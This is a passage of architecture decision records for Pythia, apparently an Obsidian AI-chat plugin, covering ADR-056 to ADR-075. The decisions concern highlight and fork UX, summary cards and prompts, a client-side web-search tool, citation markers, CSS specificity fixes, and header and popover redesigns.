**Consequence:** Favorites become a learning + action artifact. Cost is one main-model call per generation (cached thereafter). `Conversation` gains an optional `favoritesSummary` field (no migration — optional). New i18n keys added to both locales.

---

### ADR-056 — Highlight-favorite interaction fixes

**Status:** Active

**Context:** Three issues were reported against the 1.27.0 highlight-favorites UX: (1) tapping a highlight did nothing — there was no way to unfavorite by tapping; (2) removing/interacting with a highlight could make its (or others') color vanish; (3) jumping to a favorite from the navigator required two taps.

**Decision:**

1. **Tap to unfavorite.** A tap (collapsed selection) inside a `mark.p-highlight` (`onMessageClick`) selects the highlight's whole span via `rangeForHighlight` and opens the selection toolbar with the favorite button relabeled to **Unfavorite** (`setFavButtonMode`, driven by `tappedFavId`). A *dragged* selection never removes a highlight — it always creates a new favorite (overlaps allowed) — so the old "drag anchored inside a mark removes it" heuristic was deleted. This separates the two intents by gesture.

2. **Surgical removal.** `removeFavorite` now calls `removeHighlightById` (unwraps only the target favorite's marks) instead of the clear-all-then-repaint path, so removing one highlight can never drop another's color, and a failed `findRange` can't erase a surviving highlight. `repaintFavorites` also clears stale marks when a message's last favorite is gone.

3. **Single-tap jump.** The navigator item handler closes the popover first, then defers `scrollToFavorite` to `requestAnimationFrame`; `scrollToFavorite` expands a collapsed long bubble (`expandBubbleIfCollapsed`) before measuring so the mark is laid out. This removes the stale/zero-offset first measurement that caused the two-tap behavior.

4. **Toolbar order** reordered to Copy · Favorite/Unfavorite · Branch (Fork) · Insert into note · Save to inbox, per user preference.

**Consequence:** Tapping a highlight is now the primary unfavorite gesture; highlight colors are stable under add/remove; navigator jumps land on the first tap. New i18n key `unfavoriteBtn`; new pure helpers `removeHighlightById`/`rangeForHighlight` are unit-tested.

---

### ADR-057 — Summaries as top-of-conversation cards, generated only via the Send button

**Status:** Active (supersedes the summary-panel UI of ADR-053 and the favorites-modal UI of ADR-055; the underlying generation and data model are unchanged)

**Context:** The conversation summary lived in a pinned panel toggled by an input-toolbar sparkle (+ refresh icon), and the favorites summary opened in a modal launched by a ✦ navigator action. Two different surfaces for two summaries, plus several implicit auto-generation paths. The user wanted both summaries surfaced identically and generated from one obvious place.

**Decision:**
1. **Cards ("Speisekarten").** Both summaries render as collapsible cards (`.p-summary-card`) inside `.p-summary-cards`, prepended to the top of the message list so they scroll with the conversation. A card exists only when its summary exists. Collapsed by default; the expanded body shows the rendered markdown plus Copy / Save-to-note. An `IntersectionObserver` (root = `.p-chat`) re-collapses an expanded card once it scrolls out of view.
2. **Button-only generation.** A long-press on the Send button opens a popover above the button (`.p-send-menu`) with *Summarize Conversation* and *Summarize Favorites* (the latter disabled with no favorites). Choosing one generates or regenerates that summary with current context and reveals its card. This is the sole generation entry point: the auto-save-on-close summary (and its `autoSaveSummary` setting) and the note-injection auto-summary (`generateAndInjectSummary`) are removed. Resume-in-summary-mode and Fork still populate `summaryText` for their own context needs, so a conversation card may legitimately appear from those.
3. **Navigator.** The ✦ action is gone; the Favorites section label links to the favorites card when a favorites summary exists, and is greyed/non-clickable otherwise. Per-highlight jumps and the section chevron are unchanged.
4. **Removed UI.** Pinned `.p-summary-panel` + `updateSummaryBar`/`toggleSummaryPanel`/`refreshSummaryBar`, the toolbar sparkle, the panel refresh icon, and `FavoritesSummaryModal`.

**Alternatives rejected:** a pinned band that never scrolls away (doesn't match "collapses when it leaves the view"); keeping the modal alongside the card (two surfaces again); decoupling resume/fork summaries into a context-only field (larger change, breaks nothing by leaving them).

**Consequence:** One consistent surface and one generation gesture. Summaries no longer appear unbidden on close or note-injection. i18n: added `menuSummarizeConversation`, `menuSummarizeFavorites`, `conversationSummaryTitle`; removed `summarizeTooltip`, `regenerateSummaryTooltip`, `summarizeFavoritesTooltip`, `regenerateBtn`, and the auto-save keys.

---

### ADR-058 — Fork "branch-back": fork summaries anchored at their origin snippet in the source

**Status:** Active

**Context:** A fork is a separate conversation. When a user branches off a snippet to get an explanation, that explanation is stranded in the fork and they lose track of it while reading the source. The connection existed only as a thin fork banner (in the fork) and the navigator's Forks list.

**Decision:** Make the source the hub.
1. **Accent origin marks.** For every child fork (`getAll().filter(forkedFromId === source.id && forkedFromMessageId === msg.id)`), the source paints `forkedFromSelection` inside the branch message as `mark.p-fork-origin` in `--color-accent` — the same highlight-painter machinery as favorites (`paintRange` gained `className`/`dataAttr` params; `repaintForkOrigins`), a different class + `data-fork-id`. `forkedFromOccurrenceIndex` (captured at fork time via `computeOccurrenceIndex`) disambiguates repeated snippets.
2. **Inline anchor on tap.** Tapping a fork-origin mark inserts a quote block (`.p-fork-anchor`) immediately after the snippet showing one summary + "Open fork". Summary precedence: the fork's `favoritesSummary` → its `summaryText` → a "Summarize fork" button that generates on demand (`generateSummary(fork)`, cached on the fork). Only one anchor open at a time. Fork-origin taps take precedence over favorite highlights (the fork wins).
3. **Return path.** The fork's "Forked from" banner link opens the source, scrolls to the snippet, and expands its anchor (`revealForkOrigin`).
4. **Decouple summaries.** `cmdForkConversation` previously copied the source summary into the fork's `summaryText`, which post-card-rework mislabeled it as the fork's own summary. It now stores it in `forkedFromSummary`; `ContextBuilder.buildSystemPrompt` injects `summaryText ?? forkedFromSummary`, preserving the fork's source-context while keeping its own summary genuinely its own for the branch-back display.

**Alternatives rejected:** a top "Forks" card (not tied to reading position); auto-summarizing every fork (cost, and reuse-existing was preferred); making the fork's `summaryText` do double duty (the conflation this fixes).

**Consequence:** Reading the source, the branch points are visible and expandable in place; the fork↔source loop is closed both ways. Scope: one level of forking. New i18n: `summarizeForkBtn`, `openForkBtn`.

### ADR-059 — Fork anchor summaries generated via a long-press Open-fork menu

**Status:** Active (supersedes ADR-058's standalone "Summarize fork" button)

**Context:** ADR-058 gave the inline fork anchor a single "Summarize fork" button that appeared only when the fork had no summary, and only ever generated the *conversation* summary. But a fork can also carry favorites, and once a summary existed there was no in-place way to (re)generate either kind — the anchor was a dead end for anything but the first conversation summary.

**Decision:** Mirror the Send button's long-press summary menu on the anchor's **Open-fork** button.
1. **Long-press opens a menu.** A 450 ms touch+mouse long-press on "Open fork" opens a popover (`.p-fork-menu`, reusing `.p-send-menu` styling) stacked above the button; a short press still opens the fork. The press that opens the menu suppresses the click that would otherwise open the fork (`suppressNextForkOpen`), matching `suppressNextSendClick`.
2. **Two items, favorites conditional.** "Summarize conversation" (`generateSummary(fork)` → `fork.summaryText`, disabled when the fork has no messages) is always present; "Summarize favorites" (`runFavoritesSummary(fork)` → `fork.favoritesSummary`) is **offered only when the fork carries favorites** (per the request: hidden entirely, not merely disabled).
3. **Show the type just generated.** `buildForkAnchor` gained a `preferType` argument; after generating, the anchor re-renders showing the summary just produced even when both kinds exist. With no preference it stays favorites-preferred (ADR-058 precedence).
4. **Single generate control.** The standalone "Summarize fork" button is removed; the menu covers both the no-summary and regenerate cases. Regenerating overwrites in place.

**Alternatives rejected:** keeping the standalone button (couldn't reach favorites or regeneration); a native Obsidian `Menu` (renders as a mobile bottom sheet — the same reason ADR-057 chose a custom popover for the Send menu); disabling rather than hiding the favorites item on a fork with no favorites (the request asked for it to be offered only when favorites exist).

**Consequence:** The anchor is a full generate/regenerate surface consistent with the Send menu. Removed i18n: `summarizeForkBtn`. Reused: `menuSummarizeConversation`, `menuSummarizeFavorites`, `openForkBtn`, `generatingSummary`, `summaryFailed`.

### ADR-060 — Frame the previous-conversation summary as governing context

**Status:** Active

**Context:** A fork (and a "summary" resume-mode conversation) carries the source conversation's summary in the system prompt, wrapped as `<previous_conversation_summary>`. But the block was injected with **no instruction** — unlike attached notes, which get `GROUNDING_INSTRUCTION`. The model therefore treated the summary as ignorable background: a fork of a "technological revolutions" conversation, asked "show me all revolutions of Germany", answered in the generic sense (cultural, political, …) instead of staying within the technological framing the summary established. The summary was reaching the model (plumbing verified, unit-tested); it simply wasn't being *used* as context.

**Decision:** Add `PRIOR_SUMMARY_INSTRUCTION` (in `promptConstants.ts`) and prepend it to the summary block in `buildSystemPrompt`. It tells the model the summary is the *governing context* for the user's questions — interpret and answer within the topic, scope, and framing established there unless the user clearly changes the subject, keeping domain-specific questions within that domain even when the phrasing alone would be broader. Applies whenever a prior summary is present, so both forks (`forkedFromSummary`) and resume-summary conversations (`summaryText`) benefit.

**Alternatives rejected:** restating the framing inside each user message (fragile, pollutes history, not cached); relying on the tag name alone (the whole bug — a name is not an instruction); making it fork-only (resume-summary continuations have the same continuity need).

**Consequence:** Forked/resumed conversations stay on-topic with the conversation they continue. No data-model or i18n change; the instruction is prompt-only. Purely additive to the system prompt (~60 words) and inside Anthropic's cached prefix.

### ADR-061 — Content-first summary generation prompts

**Status:** Active

**Context:** The conversation- and favorites-summary generation prompts were written when summaries were used *only* as model context. Summaries now also surface **to the user inline** — the "Speisekarte" summary cards and the branch-back fork anchor (ADR-054, ADR-058). The conversation-summary prompt framed the task as "summarize this conversation for future reference" and only banned a "Summary of…" heading, so outputs opened with meta-narration ("This conversation is…", "We discussed…") that reads wrong as standalone inline content — and is now redundant with ADR-060's framing instruction on the context side.

**Decision:** Make both summary prompts **content-first** (`services/BaseProvider.ts`).
1. **Conversation summary** (`generateSummary`, `generateSummaryWithTitle`): recap the *substance* as knowledge — lead with the subject matter, with an explicit banned-openers list ("This conversation…", "In this conversation…", "The user…", "We discussed…", "Summary of…"). A positive "begin directly" instruction alone was not holding; the explicit ban is what removes the meta opener.
2. **Favorites summary** (`generateFavoritesSummary`): keep the `## Key learnings` / `## Action items` structure, but require each bullet to state the insight directly (no "The user highlighted…" / "This note says…" phrasing), and allow **omitting the `## Action items` section entirely** when no concrete actions are genuinely warranted (previously the header was mandatory, producing empty sections).

**Alternatives rejected:** two separate summaries (one for display, one for context) — doubles generation cost and storage for a difference the content-first wording already removes; post-processing to strip meta openers (brittle string surgery vs. fixing the prompt); keeping the mandatory Action-items header (emitted empty sections in the card/anchor).

**Consequence:** Summaries read as standalone recaps in the cards and fork anchor while remaining good context (paired with ADR-060). Prompt-only — no data model, no i18n, no stored-summary migration; existing summaries are unchanged until regenerated.

### ADR-062 — Client-executed web search ("research mode") over provider-native search

**Status:** Active

**Context:** Every model Pythia supports answers only from frozen training data, with no path to anything after its cutoff — unlike the "research modes" shipped by major providers. Pythia already grounds answers in vault notes but had no live-recency path. Two options existed: enable each provider's own server-side web-search tool (Anthropic `web_search`, OpenAI/Mistral built-ins), or run the search ourselves and feed results back through the existing tool loop.

**Decision:** Run the search client-side (in the plugin) and expose it as a normal tool. A single `web_search` `ToolDefinition` in `ToolHandler.getToolDefinitions` flows into all three providers automatically (each already maps the shared `ToolDefinition[]` into its own SDK shape), and `ToolHandler.execute` routes `web_search` to a new `services/WebSearchService.ts` that queries **Tavily** via Obsidian's `requestUrl`. The result string is returned through the same `onToolCall → string` contract the note-writing tools use, so `BaseProvider`'s agentic loop feeds it back for a follow-up turn with zero loop changes. A per-conversation `researchMode` flag gates the tool (independent of `writeMode`, since search is read-only and must work even when `writeMode` is `"none"`); it is toggled from a `globe` button in the input toolbar and defaults from the `webSearchDefault` setting. When on, `ContextBuilder.buildSystemPrompt` injects a `<recent_context>` block with the current date and an instruction to prefer `web_search` for time-sensitive questions and cite source URLs.

**Alternatives rejected:**
- *Provider-native search tools* — three separate integrations with divergent shapes, per-provider result/citation formats, and no vault-side control over the backend. The client tool is one implementation behind the existing tool interface.
- *`fetch` instead of `requestUrl`* — most search APIs (Tavily included) do not send CORS headers to a renderer origin; `requestUrl` runs in the Electron main process and bypasses that. The trade-off — a request in flight cannot be aborted — is acceptable for a ~1–3 s search.
- *Always injecting the date block* — gated on `researchMode` instead, so plain conversations are unchanged (and the exact-equality prompt tests stay valid); the guidance is only meaningful when the tool is available.
- *Caching fetched sources into the vault* — deferred; this pass is search + recency only.

**Consequence:** Live recency for all three providers from one tool definition and one execution branch. `WebSearchService` never throws — a missing key, HTTP error, or network failure returns an `"Error: …"` string the model reads and recovers from, matching the note-tool convention. New settings: `searchSecretName` (Tavily key via Obsidian SecretStorage), `webSearchDefault`, `webSearchMaxResults` (caps results, bounding a research turn's token cost). `Conversation`/`PythiaTemplate` gained `researchMode`; templates can preset it via `research_mode` frontmatter. i18n: added `webSearchSection`, `searchKeyName`/`Desc`, `webSearchDefaultName`/`Desc`, `webSearchMaxResultsName`/`Desc`, `researchToggleTooltip`, `research{Enabled,Disabled,NoKey}Notice`, `searchingLabel`, `searchedLabel`, `searchFailedLabel`.

### ADR-063 — Max-tokens warning surfaced at the Send button

**Status:** Active

**Context:** A per-conversation `maxTokens` persists across a provider/model switch, and the model-appropriate default (`resolveDefaultMaxTokens` — larger for reasoning models) only applies when `maxTokens` is unset. So switching a conversation onto a **reasoning model** while a small `maxTokens` is set silently truncates replies: the model spends part of that budget on hidden reasoning before any visible output. The condition was only discoverable by opening the settings modal — the wrong place, since the user notices the problem at send time.

**Decision:** Surface the warning **at the Send button**, where the user acts. A warning icon (`.p-send-hint`, `alert-triangle`, `var(--text-warning)`) appears just left of Send when `isReasoningModel(model)` and the effective max-tokens (`conv.maxTokens ?? settings.maxTokens`) is defined and `< DEFAULT_MAX_TOKENS_REASONING`. Its tooltip names the current value, the model, and the recommended floor; clicking it opens the provider/model settings modal (reusing `onModelBadgeClick`). `updateSendHint()` is driven by `updateModelBadge()`, so it refreshes on render, model change, and template apply. An **unset** max-tokens never warns — the correct default applies automatically.

**Alternatives rejected:** auto-raising a low `maxTokens` on switch (silently overrides an explicit user choice — surfacing beats mutating); warning only inside the settings modal (user sees it too late, after the truncated reply); blocking send (too aggressive — a low cap is legitimate for non-reasoning use and the user may want it anyway).

**Consequence:** The main sharp edge of mid-conversation model switching (ADR discussion) is now visible before the user sends. UI-only + one i18n key (`sendMaxTokensHint`); no data-model change. The heuristic is intentionally conservative (reasoning models + explicit low cap only) to avoid false positives.

### ADR-064 — Fork-origin highlight uses the favorites highlighter mechanism

**Status:** Active (refines ADR-058's fork-origin styling)

**Context:** ADR-058 introduced the fork-origin mark and later polish set it to `color-mix(var(--color-accent) 32%, transparent)` with a solid `var(--color-accent)` fallback. Two issues: the solid-accent fallback (used when `color-mix` is unavailable) puts normal-colored text on a fully opaque accent fill — potentially unreadable; and the fork mark and the favorite mark, though both "highlights," were built on different mechanisms (a raw tint vs. Obsidian's `--text-highlight-bg` highlighter token), so they didn't read as the same kind of mark.

**Decision:** Give the fork-origin mark the **same highlighter mechanism as favorites**, in the accent hue. Favorites paint `--text-highlight-bg` (a ~40% translucent highlight); forks now paint `color-mix(in srgb, var(--color-accent) 40%, transparent)` — the same translucency, accent-hued — with `--text-highlight-bg` itself as the readable no-`color-mix` fallback. Forks and favorites are now the same kind of highlighter, distinguished only by color (accent vs. yellow).

**Alternatives rejected:** accent underline / no fill (loses the shared "highlighter" language with favorites — the chosen consistency goal); keeping the 32% raw tint with a solid-accent fallback (the readability bug); defining a new accent-highlight CSS token (Obsidian has none, and `color-mix` on `--color-accent` expresses it without inventing a token).

**Consequence:** Consistent highlighter treatment across favorites and forks, and no unreadable fallback. CSS-only; no data-model, i18n, or logic change.

### ADR-065 — Scope view CSS above Obsidian's core selectors (specificity fixes)

**Status:** Active

**Context:** Two long-standing visual bugs turned out to share one root cause — Obsidian's own stylesheet out-ranking Pythia's by CSS specificity:
1. The fork-origin highlight (ADR-064) kept rendering yellow instead of accent. `mark.p-fork-origin` (specificity 0,1,1) only *ties* Obsidian core / theme `.markdown-rendered mark` (0,1,1), which loads after the plugin and so won, pinning the background to `--text-highlight-bg`. Favorites masked the bug because they use that same token — the tie was invisible until forks asked for a *different* color.
2. On **desktop only**, every plugin button and input rendered with a grey background. Obsidian desktop `app.css` styles `button:not(.clickable-icon)`, `input`, and `textarea` with a grey `--interactive-normal` / form-field background at (0,1,1); the plugin's component rules (`.p-tool-btn`, `.p-send`, … via `all: unset`) sit at (0,1,0) and lose. Mobile Obsidian doesn't set that background, so it never appeared there. (The codebase already half-knew this — `.p-send:not(.stop)` carried a comment about needing 0,2,0 to beat the reset's border.)

**Decision:** Make Pythia's controlling rules out-specify Obsidian's rather than tie it.
- Scope the mark rules under the view root: `.pythia-view mark.p-highlight` / `.pythia-view mark.p-fork-origin` (0,2,1), beating any `mark` rule at (0,1,1).
- Extend the global reset to `button, input, textarea` under `.pythia-view` and add `background-color: transparent` (0,1,1, loaded after core → wins the tie); buttons that want a fill opt back in at (0,2,0) — `.p-send:not(.stop)` now restores the accent fill alongside its border.

**Alternatives rejected:** `!important` (blunt, hard to override later, and unnecessary once specificity is correct); per-component `.pythia-view` prefixes on every button (far more churn than fixing the shared reset + the one solid-fill button); leaving the marks unscoped and only tweaking color values (the values were never the problem — they were being overridden wholesale).

**Consequence:** Fork highlights show the accent color; plugin controls are transparent on desktop except where they intentionally opt into a fill. CSS-only. General rule going forward: **view chrome must be scoped under `.pythia-view` (and marks as `.pythia-view mark.…`) so it out-ranks Obsidian core (0,1,1); a bare element+class tie is not enough because themes and core load after the plugin.**

### ADR-066 — Frameless components (code blocks, selection toolbar, fork anchors)

**Status:** Active (reverses ADR-046's framed-box treatment for these components)

**Context:** The "Pythia Final" design consolidates on a frameless visual language: structure comes from hairlines (`--background-modifier-border`), 2px accent left-rules, and mono micro-labels rather than filled grey boxes. ADR-046 had unified code blocks, tool-call chips and the optimizer result on the `--background-secondary` "framed box" formula. The Final design keeps that formula **only** for outline cards (summaries + the context inspector) and removes the grey fill from code blocks, the selection toolbar, and fork anchors.

**Decision:** Make code blocks and the selection toolbar frameless.
- **Code block:** `.p-code-frame` drops the `--background-secondary` fill, border and radius; it now carries only top/bottom hairlines and a header row (`.p-code-head`: `code-2` icon + language name `.p-code-lang` at mono 9px + hover/touch copy button). The `<pre>` loses its box and reserved top padding. Copy stays hover-reveal on desktop, always-visible under `@media (hover: none)`.
- **Selection toolbar:** `.pythia-sel-toolbar` swaps the grey band for the panel background (`--background-primary`) with a top hairline only, and gains a right-edge `mask-image` fade as the horizontal-carousel affordance.

**Alternatives rejected:** keeping the framed boxes (contradicts the Final language); a bespoke code-block token (the point is *removing* the fill, not renaming it); a JS-measured overflow fade for the toolbar (pure-CSS mask is simpler and the fade doubles as a permanent "scrolls sideways" hint).

**Consequence:** Calmer, typography-driven code and toolbar surfaces. Mostly CSS; the code-block decorator gains a header row and a language label. Outline cards remain the only filled component family.

### ADR-067 — Per-message turn micro-labels

**Status:** Active (reverses the earlier "no avatar or label per AI message" / "no turn dividers" rules)

**Context:** The Final design labels every turn: `DU · 14:31` right-aligned above user bubbles and `PYTHIA · SONNET 4.6 · 14:32` above AI messages (mono 9px, letter-spacing 0.08em, `--text-faint`). This supersedes the earlier decision to keep messages label-less. The model shown must reflect the model that actually produced a given message, which can differ from the conversation's current model after a switch.

**Decision:** Render a `.p-turn-label` as the first child of every message row via `renderTurnLabel()`. Add an optional `Message.model` recorded at generation time; the AI label reads `msg.model` and falls back to `Conversation.model` for legacy messages that predate the field. Time is formatted by a pure `formatClockTime()` (locale-independent 24h `HH:MM`, unit-tested). New i18n keys `turnUser` / `turnAI`.

**Alternatives rejected:** deriving the model label from the conversation only (mislabels historical turns after a model switch); storing a formatted time string on the message (redundant with the ISO `timestamp`, and not reflowable); per-turn avatars (heavier than the design's mono micro-label).

**Consequence:** Every turn is attributable at a glance. One additive, backfill-safe schema field (`Message.model`); no migration. Turn labels also appear on the streaming row (using the conversation's current model) so the live turn is labelled before it is persisted.

### ADR-068 — Wikilink note references replace the bordered pill

**Status:** Active (retires `.p-pill`)

**Context:** The Final design renders every vault-note reference as an Obsidian-style `[[wikilink]]` rather than the bordered accent pill (`.p-pill`): faint `[[`/`]]` brackets (`--text-faint`), an accent clickable name, an optional mono token estimate, and a faint `×` remove affordance. The pill's rounded border reads as a "chip/tag"; the wikilink reads as "a note", matching how the same notes appear in the vault and unifying the reference row, attachments, context inspector and sources on one visual.

**Decision:** Replace the pill DOM/CSS with a `.p-wikilink` (`.p-wikilink-bracket` / `-name` / `-tokens` / `-x`). The `.md` extension is stripped from the displayed name. The dashed circular add-button becomes a `+ Notiz` text link (`addNoteInline`, hover → accent). The horizontal-scroll container (`.p-pills`) is kept as-is.

**Alternatives rejected:** keeping the pill (contradicts the Final language and the "outline cards are the only bordered family" rule); rendering references through Obsidian's real internal-link machinery (heavier, and these are context attachments with custom open/remove behavior, not literal document links).

**Consequence:** Note references read natively as notes across every surface. CSS + one DOM builder changed; the same `.p-wikilink` markup will be reused by the context inspector and citation source rows in later phases.

### ADR-069 — Context-budget bar in the header; token estimate beside Send

**Status:** Active

**Context:** The Final design surfaces how full the model's context window is as a 3px bar directly under the header row (fill = usage / window), turning warning-colored with a header percent chip past ~80%. It also moves the next-send token estimate out of the Send button label — the button reads just "Senden"/"Stopp" — into a mono label immediately left of the button. `models/knownModels.ts` already exposes `getContextWindow(model)`.

**Decision:** Add `.p-ctx-bar` (track + `.p-ctx-bar-fill`) between the header and chat, and a `.p-ctx-chip` in the header. `updateContextBar()` computes usage from the last message carrying `tokenUsage` (`inputTokens + outputTokens` — the context as of the last exchange, excluding the unsent draft) over `getContextWindow(conv.model)`; at `frac >= 0.8` it adds `.warn` (fill → `--text-warning`) and shows the percent chip. Both the bar and chip scroll the conversation to the top on click (the context inspector will expand there in the next phase). `updateSendBtnLabel()` now only sets the mono `.p-send-estimate` ("nächste ~Xk", key `nextSendEstimate`) and delegates the bar to `updateContextBar()`. The dead `sendBtnEstTitle` key was removed (enforced by the i18n dead-key test).

**Alternatives rejected:** a composer-level budget banner (the design deliberately frees the composer of this and centralizes budget in the header); recomputing usage by re-tokenizing the whole history each keystroke (the last turn's `inputTokens` already is the measured context size — cheaper and more accurate than an estimate); keeping the estimate in the button label (crowds the button and fights the "Senden/Stopp only" spec).

**Consequence:** Budget is always visible without opening anything, and the composer footer is quieter. No data-model change; usage reads existing `tokenUsage`. Numbers still use the app's existing dot-decimal short format (e.g. `~4.3k`) rather than the mockup's German comma — locale-aware number formatting is a separate, app-wide change.

### ADR-070 — Minimal empty state (F6) + effort segmented control (F8)

**Status:** Active

**Context:** Two small Final-design pieces. (F6) The empty conversation should be a calm, centered welcome — accent sparkle, "Womit kann ich helfen?", and three mono keycap hints (`#` attach note, `⌘P` commands, `⇧↵` newline) — not a paragraph of prose. (F8) The conversation-settings Effort control should be a segmented Niedrig/Mittel/Hoch control (active = accent fill) rather than a dropdown.

**Decision:** (F6) Add `renderWelcome()` producing `.p-welcome` (sparkle + `.p-welcome-title` + `.p-welcome-hints` with `.p-keycap` chips), used for every empty-conversation branch (new conversation, and after deleting the last exchange). The no-*active*-conversation fallback keeps its plain hint. New keys `emptyHeading` / `emptyHintAttach` / `emptyHintCommands` / `emptyHintNewline`; the now-dead `startConversationBelow` was removed. (F8) Replace the effort dropdown with a `.p-effort-seg` segmented control, **keeping a leading "Standard" segment** for "no override" — the semantic the old empty dropdown option carried, which a bare Low/Mid/High control cannot express. The disabled state (model doesn't support effort) greys and disables the segments.

**Alternatives rejected:** a three-segment control with no "Standard" (silently loses the "no override" state — a behavior regression); reusing `.pythia-empty` for F6 (it's a text block, not the centered sparkle layout); a separate reset button for effort (an extra control where a segment does the job).

**Consequence:** The empty panel matches F6 and the settings modal matches F8 without dropping the override semantics. Keycaps show `⌘P` literally on all platforms (not remapped to Ctrl on Windows/Linux) — acceptable for a hint; a platform-aware keycap is a later refinement.

### ADR-071 — Context inspector card (F2/F3)

**Status:** Active

**Context:** The Final design adds a context inspector: an outline card at the top of the message list (with the summary cards) that makes the prompt's context legible. In normal mode it lists each context note as a wikilink with its token estimate, a `+ Notiz hinzufügen` action and a system-prompt estimate; when the window is ≥80% full it becomes a budget breakdown — conversation history (with message count), each note, and the system prompt, each with a 64px mini-bar and token value, plus an "almost full" warning row with a `Zusammenfassen` action.

**Decision:** Render the inspector into a stable `.p-inspector-wrap` created just under `.p-summary-cards` on every full rebuild; `fillContextInspector()` (re)builds the card and is also called from `renderReferencePills()` so add/remove of notes refreshes it live. It is shown only when there are context notes **or** the budget is tight (no empty card otherwise). Usage/window come from the last turn's `tokenUsage` over `getContextWindow(model)` (same source as the header bar); the system-prompt estimate reuses `buildSystemPrompt()` + `estimateTokensFromText()`; per-note tokens are `round(bytes / 4)`. History tokens in breakdown mode are `used − notes − system`. The `Zusammenfassen` button reuses the existing `generateConversationSummary()`. The card is `--background-primary` filled (the outline-card family) and collapsed by default; open state persists across rebuilds within the session.

**Alternatives rejected:** always showing the inspector even with no notes (noise); a separate token-accounting pass (the header already derives usage from `tokenUsage` — reuse it); making the system-prompt row removable (it isn't user-editable context); computing exact per-source tokens by re-tokenizing note bodies each render (the byte/4 estimate matches the reference-row estimate and is far cheaper).

**Consequence:** Users can see and prune what fills the window, and get a one-tap path to condense history before hitting the limit. Reuses existing token accounting and the wikilink + summary plumbing; no data-model change.

### ADR-072 — Model-declared citations (F2/F11)

**Status:** Active

**Context:** The Final design shows numbered citation chips inside AI text (¹²) that map to a sources row under the message (a single `QUELLEN` row, or split `WEB`/`VAULT` rows in research mode). The RAG pipeline does not track which note produced which claim — but the model already receives note paths (`<attached_note path=…>`) and web results, and is already asked to cite. The gap is turning free-text citing into a structured, renderable contract.

**Decision:** A model-declared marker contract, parsed and numbered by Pythia.
- **Marker:** `⟦cite:note:<path>⟧` and `⟦cite:web:<domain>⟧`. The kind prefix removes vault/web ambiguity; `⟦ ⟧` are not Markdown and the web form is a bare domain (no scheme), so a marker survives `MarkdownRenderer.render()` as literal text — no wikilink transform, no URL autolinking — which is what lets it be painted afterward. The instructions live in `GROUNDING_INSTRUCTION` (notes, gated on attached notes) and the research/recency block (web, gated on research mode), so citations are only requested when a real source exists.
- **Parsing:** pure `services/citations.ts` (`parseCitations`, `stripCitationMarkers`, `eachCitationSegment`) — deduped by (kind, ref), numbered by first appearance, unit-tested.
- **State:** an additive `Message.sources` (`MessageSource[]`), set on the assistant turn; legacy/absent → parsed from content on render (backfill-safe).
- **Render:** `paintCitations()` walks text nodes and swaps each marker for a `.p-cite` chip (mirrors the favorites re-paint since `MarkdownRenderer` rebuilds the DOM each time); `renderSourcesRow()` appends `QUELLEN` or `WEB`+`VAULT` rows. A chip/link opens the note or `https://<domain>`.
- **Export hygiene:** `stripCitationMarkers()` is applied in `NoteWriter.appendConversationSlice` so saved notes never carry raw markers; selection copy/insert read painted DOM text, which already has none.

**Alternatives rejected:** `[[cite:…]]` (Obsidian renders it as an internal link); embedding raw URLs in markers (autolinking splits the marker across nodes); numbering by the model (it can't know the final order, and duplicates break); a retrieval-grounded citation index (a much larger pipeline change — this is model-declared attribution, explicitly scoped as such). Degrades gracefully: no markers → no chips, no row.

**Consequence:** Sourced answers are attributable inline with no retrieval-layer change. One additive schema field; markers only appear with notes/research attached. Not yet done: the F11 token line "· N Suchen" search count (needs per-message search tracking) and German comma number formatting.

### ADR-073 — Fork branch tree in the navigator (F5)

**Status:** Active (refines the flat Forks list from ADR-054's navigator)

**Context:** Branching is the hero feature; the Final design shows the `#` navigator's Abzweigungen section as a **tree** — the source conversation (root) with a `Quelle` tag, its child forks indented under a vertical rule, each child a status dot + name + (active → tinted with an `aktiv` tag / else message count) — rather than the previous flat list of a conversation's direct forks.

**Decision:** Compute the fork family from the store: the root is the current conversation's parent (`forkedFromId`) when it is a fork, else the current conversation; children are all conversations forked from that root. Render a `.p-nav-tree-source` row (fork icon + name + `Quelle`) and a `.p-nav-tree-children` container (1px left rule) of `.p-nav-tree-item` rows (`.p-nav-dot` + name + `aktiv`/count). The current conversation's row — source or child — gets `.active` (accent 8% tint). Rows open their conversation via the existing `setActiveConversation`. New keys `navSourceTag` / `navActiveTag`.

**Alternatives rejected:** a full recursive multi-level tree (forks-of-forks) — the data model is one level deep in practice and the mock shows one level; a deeper tree can extend `.p-nav-tree-children` later; keeping the flat list (loses the source/sibling context that makes branching legible).

**Consequence:** From any fork you can see and jump to its source and siblings, with the active branch marked — the navigation the hero feature needs. Store-only reads; no data-model change.

### ADR-074 — Anchored model popover (F7)

**Status:** Active

**Context:** The Final design changes the model chip from a shortcut that opens the full conversation-settings modal (F8) into an anchored quick-pick popover: provider groups (ANTHROPIC/OPENAI/MISTRAL), each row a model name + right-aligned context window (1M/200k/128k), a `Reasoning` tag on reasoning models, an accent check on the active row, and a footer `Gesprächseinstellungen…` that still opens the full modal.

**Decision:** `openModelPopover()` builds a `.p-model-pop` from `MODEL_CATALOG` (skipping `hidden`), positioned `fixed` from the chip's bounding rect but kept a DOM descendant of `.pythia-view` so the scoped control styles still out-rank Obsidian core (ADR-065). Selecting a row applies provider+model immediately (`applyModelChoice` → save + `updateModelBadge`) and closes; the footer opens the existing `ConversationSettingsModal`. Toggle on re-click; close on outside-click or Escape; torn down on view close and rebuild. The chip gets `.open` (accent inset border) while the popover is up. New keys `reasoningTag` / `openConvSettings`.

**Alternatives rejected:** replacing the settings modal entirely (temperature/effort/max-tokens still need it — the popover complements it via the footer); a native Obsidian `Menu` (renders as a bottom sheet on mobile, not anchored to the chip — same reason the summary menu is hand-rolled); appending to `document.body` (would lose the `.pythia-view` scoping that keeps Obsidian's grey button reset from repainting the rows).

**Consequence:** One-tap model switching from the header, full settings one tap deeper. Reuses the model catalog and settings modal; no data-model change.

### ADR-075 — Anchored quick switcher on title click (F9)

**Status:** Active (additive — the command-palette fuzzy modal remains)

**Context:** The Final design opens conversation switching from the header title as an anchored panel (inset under the title, shadowed) with a search field, result rows showing a mono `Model · N Nachrichten · date` sub-line, forks indented under their source with a branch icon and `Zweig · N Nachrichten`, hover-delete, keyboard nav, and a footer key-hint — distinct from the centered fuzzy `ConversationSuggestModal`. The agreed direction keeps three switching surfaces: this anchored switcher (title click), the in-panel history (F10), and the existing modal (command palette).

